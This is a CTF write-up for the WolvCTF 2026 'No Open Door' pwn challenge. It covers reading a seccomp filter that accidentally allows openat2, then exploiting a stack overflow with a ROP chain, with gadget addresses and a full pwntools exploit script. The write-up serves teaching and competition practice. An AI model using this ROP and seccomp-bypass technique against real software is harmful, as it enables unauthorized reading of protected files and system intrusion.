---
title: No Open Door - Reading a seccomp Filter and Using openat2
tags:
  - ctf
  - pwn
  - seccomp
  - openat2
  - syscalls
  - wolvctf
status: complete
updated: 2026-11-22
---

# 09 - No Open Door

**Service:** `nc no-open-door.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (12).gz` → `no-open-door`
**Flag:** `wctf{y0u_f0rg0t_t0_cl0se_0penat2}`

> [!abstract] One-line summary
> The seccomp filter blocks `open` (2) and `execve` (59) but allows syscall **437 - `openat2`**. We ROP-call `openat2`, `read`, and `write` to print the flag without ever executing a shell.

## 1. Recon

```bash
$ file no-open-door
ELF 64-bit LSB executable, statically linked, not stripped

$ checksec --file=no-open-door
RELRO           STACK CANARY      NX            PIE
Partial RELRO   Canary found      NX enabled    No PIE
```

Symbols of interest:

```text
4016f5  read_full
401761  g10           -> pop r10 ; ret
40176b  fd_to_rdi     -> xchg rdi, rax ; ret
401771  install_filter
401a2d  main
```

The presence of `pop r10` and `xchg rdi,rax` is a huge hint: syscall arguments and fd juggling are coming.

## 2. The vulnerable function

```asm
main:
  puts("sandbox rental unit. no exec, no open.")
  call install_filter
  lea rax, [rbp-0x40]
  mov edx, 0x200          ; 512 bytes
  call read_full
```

Buffer at `rbp-0x40` (64 bytes), 512 bytes read → **offset to RIP = 0x48**.

No canary instructions in `main`, so despite `checksec` reporting a canary in the binary, the overflow is clean.

## 3. Decoding the seccomp filter

`install_filter` constructs a `sock_filter` array on the stack. Each entry is 8 bytes:

```c
struct sock_filter {
    __u16 code;   // LD / JEQ / RET
    __u8  jt;     // jump if true
    __u8  jf;     // jump if false
    __u32 k;      // constant
};
```

Translating the disassembly:

| # | Instruction | Meaning |
|---|---|---|
| 0 | `LD W ABS k=4` | load architecture |
| 1 | `JEQ k=0xc000003e, jt=1, jf=0` | if x86-64, skip kill |
| 2 | `RET k=0x80000000` | **KILL_PROCESS** |
| 3 | `LD W ABS k=0` | load syscall number |
| 4 | `JEQ k=0, jt=0, jf=1` | `read` → allow |
| 6 | `JEQ k=1` | `write` → allow |
| 8 | `JEQ k=0x1b5` | **437 → allow** |
| 10 | `JEQ k=9` | `mmap` → allow |
| 12 | `JEQ k=0xe7` | `exit_group` → allow |
| 14 | `JEQ k=0xc` | `brk` → allow |
| 16 | `JEQ k=0xf` | `rt_sigreturn` → allow |
| 18 | `JEQ k=3` | `close` → allow |
| 20 | `JEQ k=8` | `lseek` → allow |
| 22 | `RET k=0x80000000` | KILL_PROCESS |

Whitelist: `read`, `write`, **437**, `mmap`, `exit_group`, `brk`, `rt_sigreturn`, `close`, `lseek`.

> [!important] The mistake
> Syscall **437 on x86-64 is `openat2`**, not `openat`. `openat` is 257. The author blocked `open` (2) but accidentally allowed the much more capable `openat2`.

## 4. openat2 signature

```c
int openat2(int dirfd, const char *pathname,
            struct open_how *how, size_t size);

struct open_how {
    __u64 flags;    // O_RDONLY = 0
    __u64 mode;     // 0
    __u64 resolve;  // 0 is fine
};                  // 24 bytes
```

Syscall arguments:

```text
rax = 437
rdi = AT_FDCWD  (-100)
rsi = pointer to "/flag"
rdx = pointer to open_how
r10 = 24         (sizeof open_how)   <-- why g10 exists
```

After it returns, `rax` holds the fd. `fd_to_rdi` (`xchg rdi,rax`) moves it into `rdi` for the following `read`.

## 5. Gadgets

Found with pwntools `ROP.find_gadget` and a raw byte search:

| Purpose | Address | Instruction |
|---|---|---|
| set arg1 | `0x40212f` | `pop rdi ; ret` |
| set arg2 | `0x40a13e` | `pop rsi ; ret` |
| set arg3 | `0x401766` | `pop rdx ; ret` (inside `g10`) |
| set arg4 | `0x401765` | `pop r10 ; ret` (`g10`) |
| set syscall nr | `0x448167` | `pop rax ; ret` |
| fd juggling | `0x40176b` | `xchg rdi, rax ; ret` |
| syscall | `0x414b36` | `syscall ; ret` |
| alignment | `0x40101a` | `ret` |

> [!warning] The syscall gadget that lied
> pwntools first suggested `syscall` at `0x401ee4`. Its actual bytes are:
> ```asm
> 401ee0: xor edi,edi
> 401ee2: mov eax,edx
> 401ee4: syscall
> 401ee6: jmp 401ee0
> ```
> After our syscall it jumped back and issued a **second** syscall with `rax = edx` (256), which seccomp killed with SIGSYS. A clean `syscall; ret` exists at `0x414b36` - use that one.

## 6. The chain

```text
'A' * 0x40 + 'B' * 8 + ret        overflow + alignment
-- read(0, 0x4c9000, 0x100) --
pop rdi; 0
pop rsi; 0x4c9000
pop rdx; 0x100
pop rax; 0
syscall
-- openat2(AT_FDCWD, "/flag", 0x4c9020, 24) --
pop rdi; -100
pop rsi; 0x4c9000
pop rdx; 0x4c9020
pop r10; 24
pop rax; 437
syscall
xchg rdi, rax                     rdi = fd
-- read(fd, 0x4c9400, 0x80) --
pop rsi; 0x4c9400
pop rdx; 0x80
pop rax; 0
syscall
-- write(1, 0x4c9400, 0x80) --
pop rdi; 1
pop rsi; 0x4c9400
pop rdx; 0x80
pop rax; 1
syscall
-- exit_group(0) --
pop rdi; 0
pop rax; 231
syscall
```

Stage 2 (read into bss):

```text
"/flag\0" padded to 0x20
+ struct open_how { 0, 0, 0 }   (24 bytes)
```

## 7. Full PoC

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'warn'

HOST = 'no-open-door.wolvctf-2026.kctf.cloud'
PORT = 1337

POP_RDI = 0x40212f
POP_RSI = 0x40a13e
POP_RDX = 0x401766
POP_R10 = 0x401765
POP_RAX = 0x448167
SYSCALL = 0x414b36      # syscall ; ret  (clean)
XCHG    = 0x40176b
RET     = 0x40101a

PATH = 0x4c9000
HOW  = 0x4c9020
BUF  = 0x4c9400

def pop(reg, val):
    gadgets = {'rdi': POP_RDI, 'rsi': POP_RSI, 'rdx': POP_RDX,
               'r10': POP_R10, 'rax': POP_RAX}
    return p64(gadgets[reg]) + p64(val)

def syscall(nr, regs):
    return b''.join(pop(r, v) for r, v in regs.items()) \
           + p64(POP_RAX) + p64(nr) + p64(SYSCALL)

chain  = syscall(0,   {'rdi': 0, 'rsi': PATH, 'rdx': 0x100})
chain += syscall(437, {'rdi': (1<<64)-100, 'rsi': PATH, 'rdx': HOW, 'r10': 24})
chain += p64(XCHG)
chain += syscall(0,   {'rsi': BUF, 'rdx': 0x80})
chain += syscall(1,   {'rdi': 1, 'rsi': BUF, 'rdx': 0x80})
chain += syscall(231, {'rdi': 0})

stage1  = b'A' * 0x40 + b'B' * 8 + p64(RET) + chain
stage1 = stage1.ljust(0x200, b'\x00')

stage2 = b'/flag\x00'.ljust(0x20, b'\x00') + p64(0) * 3

io = remote(HOST, PORT)
io.recvuntil(b'sandbox rental unit. no exec, no open.')
io.send(stage1)
sleep(0.3)
io.send(stage2)
print(io.recvall(timeout=5).decode())
```

## 8. Output

```text
wctf{y0u_f0rg0t_t0_cl0se_0penat2}
```

## 9. Lessons

- **Read the filter, do not trust the description.** "No open, no exec" still left `openat2` available.
- Know your syscall numbers: `open`=2, `openat`=257, `openat2`=437, `read`=0, `write`=1, `execve`=59, `exit_group`=231.
- Syscalls use `r10` for argument 4. A `pop r10` gadget is a signal that a syscall with four arguments is intended.
- Verify that a `syscall` gadget is followed by `ret`; otherwise you get an extra, uncontrolled syscall.
- `xchg rdi, rax` is a neat trick to feed a syscall's return value (a file descriptor) into the next syscall's first argument.

## Next

[[10 - Cheat Sheet and Glossary]] for a compact reference you can keep open during future challenges.
